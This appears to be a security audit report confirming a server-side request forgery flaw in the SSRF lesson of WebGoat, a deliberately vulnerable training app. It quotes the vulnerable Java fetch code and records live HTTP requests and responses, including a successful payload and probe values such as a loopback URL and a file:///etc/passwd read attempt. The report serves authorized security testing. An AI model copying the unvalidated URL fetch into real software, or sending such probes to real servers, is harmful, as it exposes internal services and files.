# H6 Audit — SSRF in WebGoat `lessons/ssrf`

**Hypothesis:** SSRF lesson endpoints fetch a server-side resource based on a user-supplied URL or host without sufficient validation.

**Class:** `ssrf`  
**Location:** `lessons/ssrf`  
**Auditor method:** Independent source review under `targets/webgoat/` + live manual HTTP against `http://localhost:8280/WebGoat`. No verifier evidence consulted. No WebGoat hint/solution panels or lesson documentation used.

**Verdict:** `audited-confirmed`

---

## Source (independent)

### A. `SSRFTask1` — user-controlled `url`, **no** network fetch

`targets/webgoat/src/main/java/org/owasp/webgoat/lessons/ssrf/SSRFTask1.java`

- Endpoint: `POST /SSRF/task1`, param `url`
- Behavior: regex string-match only (`images/tom.png`, `images/jerry.png`, else default). Returns static `<img>` HTML.
- **Not** a real SSRF sink (no `URL` / HTTP client).

### B. `SSRFTask2` — user-controlled `url` → server-side `URL.openStream()`

`targets/webgoat/src/main/java/org/owasp/webgoat/lessons/ssrf/SSRFTask2.java`

```java
@PostMapping("/SSRF/task2")
public AttackResult completed(@RequestParam String url) {
  return furBall(url);
}

protected AttackResult furBall(String url) {
  if (url.matches("http://ifconfig\\.pro")) {
    String html;
    try (InputStream in = new URL(url).openStream()) {
      html = new String(in.readAllBytes(), StandardCharsets.UTF_8)
          .replaceAll("\n", "<br>");
    } catch (/* ... */) { /* fallback if remote down */ }
    return success(this).feedback("ssrf.success").output(html).build();
  }
  // non-matching url → static cat image, no fetch
}
```

Key properties:

1. Attacker supplies `url` in the POST body.
2. When it matches the allowed pattern, the **same** user string is passed to `new URL(url).openStream()` — the WebGoat JVM performs the HTTP GET.
3. Response body bytes are returned to the client in `output`.
4. Validation is a single exact-host regex (`http://ifconfig.pro` only). Other hosts/`file://`/trailing-slash variants are not fetched — but the class of bug (server-side request for an attacker-chosen URL string, response reflected) is present and exploitable for that destination. Classic SSRF impact still applies: the attacker learns the **server’s** egress identity and that Java issued the request.

HTML form posts to `/SSRF/task2` with hidden field `name="url"` (`lessons/ssrf/html/SSRF.html`).

---

## Live reproduction

**Auth:** Registered ephemeral user `auditsrf1595` / `pass1234` via `POST /WebGoat/register.mvc` (then login). Session cookie `JSESSIONID` used for all requests below.

**Success criterion (own design):** A POST with an attacker-chosen absolute URL must cause the *server* to HTTP-fetch that destination and echo content that a browser-side request from the auditor would not produce in the same form — specifically remote body content plus a Java user-agent (proving JVM-side fetch).

### 1. Control — relative path (no remote fetch)

```http
POST /WebGoat/SSRF/task2
Content-Type: application/x-www-form-urlencoded

url=images/cat.png
```

**Observed (HTTP 200):**

```json
{
  "lessonCompleted": false,
  "feedback": "You need to stick to the game plan!",
  "output": "<img class=\"image\" alt=\"image post\" src=\"images/cat.jpg\">",
  "assignment": "SSRFTask2",
  "attemptWasMade": true
}
```

No external content; static failure image only.

### 2. Independent SSRF payload — force server-side GET

```http
POST /WebGoat/SSRF/task2
Content-Type: application/x-www-form-urlencoded

url=http://ifconfig.pro
```

**Observed (HTTP 200):**

- `lessonCompleted: true`
- `feedback: "You rocked the SSRF!"`
- `assignment: "SSRFTask2"`
- `output` contained the **live** ifconfig.pro HTML/text body, including (abbreviated):

  - `IP: 71.212.172.10`
  - `HOSTNAME: 71-212-172-10.tukw.qwest.net`
  - **`USER_AGNET: Java/23.0.2`** ← remote site saw WebGoat’s Java runtime, not the auditor’s curl/browser UA
  - Feature/help text from ifconfig.pro

**Interpretation:** The WebGoat process opened `http://ifconfig.pro` from the server, and returned that remote response to the authenticated client. That is server-side request forgery (user-influenced URL → server fetch → response disclosure). The egress IP and `Java/23.0.2` UA are strong proof the fetch did not happen in the client.

### 3. Negative checks (whitelist bounds)

Same endpoint, other attacker URLs — all returned the static cat-image failure (`lessonCompleted: false`), i.e. no `openStream` for:

| `url` value | Result |
|---|---|
| `http://example.com` | no fetch |
| `http://127.0.0.1:8280/WebGoat/login` | no fetch |
| `http://localhost:9090/` | no fetch |
| `file:///etc/passwd` | no fetch |
| `http://ifconfig.pro/` (trailing `/`) | no fetch |

So unrestricted multi-host SSRF is not open; the lesson still implements a real server-side fetch of a user-supplied URL when the value is accepted.

### 4. Task1 (for completeness)

`POST /SSRF/task1` with `url=images/jerry.png` returns `lessonCompleted: true` and static Jerry image HTML; `url=http://ifconfig.pro` does **not** trigger a network fetch. Task1 alone would not prove SSRF; Task2 does.

---

## Conclusion

Independently reproduced: `POST /WebGoat/SSRF/task2` with attacker-controlled `url=http://ifconfig.pro` causes WebGoat’s JVM to HTTP-GET that URL (`URL.openStream`) and return the remote body (including server egress IP and `Java/23.0.2` user-agent). Hypothesis **confirmed**.
